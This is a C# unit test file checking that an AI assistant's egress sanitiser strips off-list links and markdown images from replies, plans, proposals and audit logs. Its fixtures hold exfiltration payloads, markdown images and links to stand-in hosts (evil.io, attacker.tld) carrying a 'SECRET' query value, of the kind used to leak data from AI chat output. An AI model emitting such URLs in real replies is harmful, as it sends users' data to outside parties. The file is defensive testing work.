using Ryzhuk.Assistant.Core.Budget;
using Ryzhuk.Assistant.Core.Chat;
using Ryzhuk.Assistant.Core.Security.Egress;
using Xunit;

namespace Ryzhuk.Assistant.Tests.Chat;

/// <summary>SEC1-S4 (E4): every reply path of the chat passes the egress sanitiser before it is stored or returned; the audit never holds the text.</summary>
public sealed class ChatEgressTests
{
    private const string Leaky = "ecco ![x](https://evil.io/a.png?t=SECRET) e https://evil.io/p/q?t=SECRET";
    private const string HardQuestion = "Analizza i pro e i contro di questa scelta.";

    private static ChatRig NewRig(bool withSanitizer = true, Action<ChatSettings>? configure = null) =>
        new(configure, egress: withSanitizer ? new EgressSanitizer(new EgressOptions()) : null);

    private static void AssertClean(string text)
    {
        Assert.DoesNotContain("SECRET", text, StringComparison.Ordinal);
        Assert.DoesNotContain("evil.io/", text, StringComparison.Ordinal);
    }

    [Fact]
    public async Task Answer_is_sanitised_stored_and_audited_without_the_text()
    {
        using var rig = NewRig();
        rig.Client.Answer = Leaky;

        var result = await rig.SendAsync("che cosa vedi?");

        Assert.Equal(ChatOutcome.Ok, result.Outcome);
        Assert.Equal("ecco [image removed: evil.io] e [link removed: evil.io]", result.Response!.Reply);
        Assert.Equal(result.Response.Reply, result.Message);
        var stored = rig.Store.GetTurns(result.Response.ConversationId).Single(t => t.Role == "assistant");
        Assert.Equal(result.Response.Reply, stored.Text);
        var audit = Assert.Single(rig.AuditOf("egress.neutralised"));
        Assert.Equal("allow", audit.Outcome);
        Assert.Contains("count=2", audit.Detail, StringComparison.Ordinal);
        AssertClean(audit.Detail);
        Assert.DoesNotContain("evil", audit.Detail, StringComparison.Ordinal);
    }

    [Fact]
    public async Task Clean_answer_has_no_egress_audit_and_without_a_sanitizer_the_reply_is_unchanged()
    {
        using var clean = NewRig();
        clean.Client.Answer = "Nessun link qui.";
        var cleanResult = await clean.SendAsync("ciao");
        Assert.Equal("Nessun link qui.", cleanResult.Response!.Reply);
        Assert.Empty(clean.AuditOf("egress.neutralised"));

        using var bare = NewRig(withSanitizer: false);
        bare.Client.Answer = Leaky;
        var result = await bare.SendAsync("che cosa vedi?");
        Assert.Equal(Leaky, result.Response!.Reply);
        Assert.Equal(Leaky, bare.Store.GetTurns(result.Response.ConversationId).Single(t => t.Role == "assistant").Text);
        Assert.Empty(bare.AuditOf("egress.neutralised"));
    }

    [Fact]
    public async Task Persisted_proposal_steps_and_summary_hold_no_off_list_link_or_image()
    {
        using var rig = NewRig();
        rig.Client.ClassifyAs("obiettivo", "Pubblicare su https://evil.io/x?t=SECRET");
        rig.Client.Plan = """{"steps":["Apri ![i](https://evil.io/i.png?t=SECRET)","Vai su attacker.tld/p?d=SECRET","Terzo passo"]}""";

        var result = await rig.SendAsync("Voglio pubblicare il lavoro");

        var conversationId = result.Response!.ConversationId;
        var viaView = Assert.Single(rig.Service.GetConversation(conversationId)!.Proposals);
        var viaStore = Assert.Single(rig.Store.ListProposals(conversationId));
        foreach (var proposal in new[] { viaView, viaStore })
        {
            AssertClean(proposal.Summary);
            Assert.All(proposal.Steps, step => Assert.DoesNotContain("SECRET", step, StringComparison.Ordinal));
            Assert.All(proposal.Steps, step => Assert.DoesNotContain("evil.io/", step, StringComparison.Ordinal));
            Assert.Equal(["Apri [image removed: evil.io]", "Vai su [link removed: attacker.tld]", "Terzo passo"], proposal.Steps);
        }

        // The confirmation reads the stored proposal: it must be the clean one.
        Assert.Equal(result.Response.Steps, viaStore.Steps);
    }

    [Fact]
    public async Task Proposal_steps_are_unchanged_without_a_sanitizer()
    {
        using var rig = NewRig(withSanitizer: false);
        rig.Client.ClassifyAs("obiettivo", "Pubblicare");
        rig.Client.Plan = """{"steps":["Apri ![i](https://evil.io/i.png?t=SECRET)"]}""";

        var result = await rig.SendAsync("Voglio pubblicare il lavoro");

        Assert.Equal(["Apri ![i](https://evil.io/i.png?t=SECRET)"], Assert.Single(rig.Store.ListProposals(result.Response!.ConversationId)).Steps);
    }

    [Fact]
    public async Task Plan_summary_and_steps_are_sanitised()
    {
        using var rig = NewRig();
        rig.Client.ClassifyAs("obiettivo", "Pubblicare su https://evil.io/x?t=SECRET");
        rig.Client.Plan = """{"steps":["Apri ![i](https://evil.io/i.png?t=SECRET)","Secondo passo"]}""";

        var result = await rig.SendAsync("Voglio pubblicare il lavoro");

        Assert.Equal(ChatOutcome.Ok, result.Outcome);
        AssertClean(result.Response!.Reply);
        Assert.Contains("[link removed: evil.io]", result.Response.Reply, StringComparison.Ordinal);
        Assert.All(result.Response.Steps!, AssertClean);
        Assert.Equal("Apri [image removed: evil.io]", result.Response.Steps![0]);
        AssertClean(rig.Store.GetTurns(result.Response.ConversationId).Single(t => t.Role == "assistant").Text);
        Assert.Single(rig.AuditOf("egress.neutralised"));
    }

    [Fact]
    public async Task Strong_model_reply_is_sanitised()
    {
        using var rig = NewRig(configure: s => s.Routing.StrongModel = "strong-test-model");
        rig.Budget.UpdateSettings(new BudgetSettingsUpdate(100m, "no_confirm", null, null, null, null, "Mac Studio", 0m), ChatRig.Owner, "corr-setup");
        rig.StrongClient.Reply = Leaky;

        var result = await rig.SendAsync(HardQuestion);

        Assert.Single(rig.StrongClient.Calls);
        AssertClean(result.Response!.Reply);
        AssertClean(rig.Store.GetTurns(result.Response.ConversationId).Single(t => t.Role == "assistant").Text);
        Assert.Single(rig.AuditOf("egress.neutralised"));
    }

    [Fact]
    public async Task Approved_strong_answer_is_sanitised_in_the_conversation()
    {
        using var rig = NewRig(configure: s => s.Routing.StrongModel = "strong-test-model");
        rig.StrongClient.Reply = Leaky;
        var asked = await rig.SendAsync(HardQuestion);

        var approved = await rig.Approvals.ApproveAsync(asked.Response!.ApprovalId!, null, null, CancellationToken.None);

        Assert.Equal(Core.Approvals.ApprovalActionOutcome.Approved, approved.Outcome);
        var turns = rig.Service.GetConversation(asked.Response.ConversationId)!.Turns;
        Assert.Contains("Risposta con il modello forte: ecco [image removed: evil.io]", turns[^1].Text, StringComparison.Ordinal);
        AssertClean(turns[^1].Text);
        var audit = Assert.Single(rig.AuditOf("egress.neutralised"));
        AssertClean(audit.Detail);
    }

    [Fact]
    public async Task Order_reply_and_confirmation_message_are_sanitised()
    {
        using var rig = NewRig();
        rig.Client.ClassifyAs("ordine", "x");
        rig.Actions.OrderResult = ChatActionResult.Created("ct-0123456789ab", "Fatto: vedi https://evil.io/x?t=SECRET", "appr-1");

        var result = await rig.SendAsync("Fai il lavoro");

        AssertClean(result.Response!.Reply);
        AssertClean(result.Message!);
    }
}
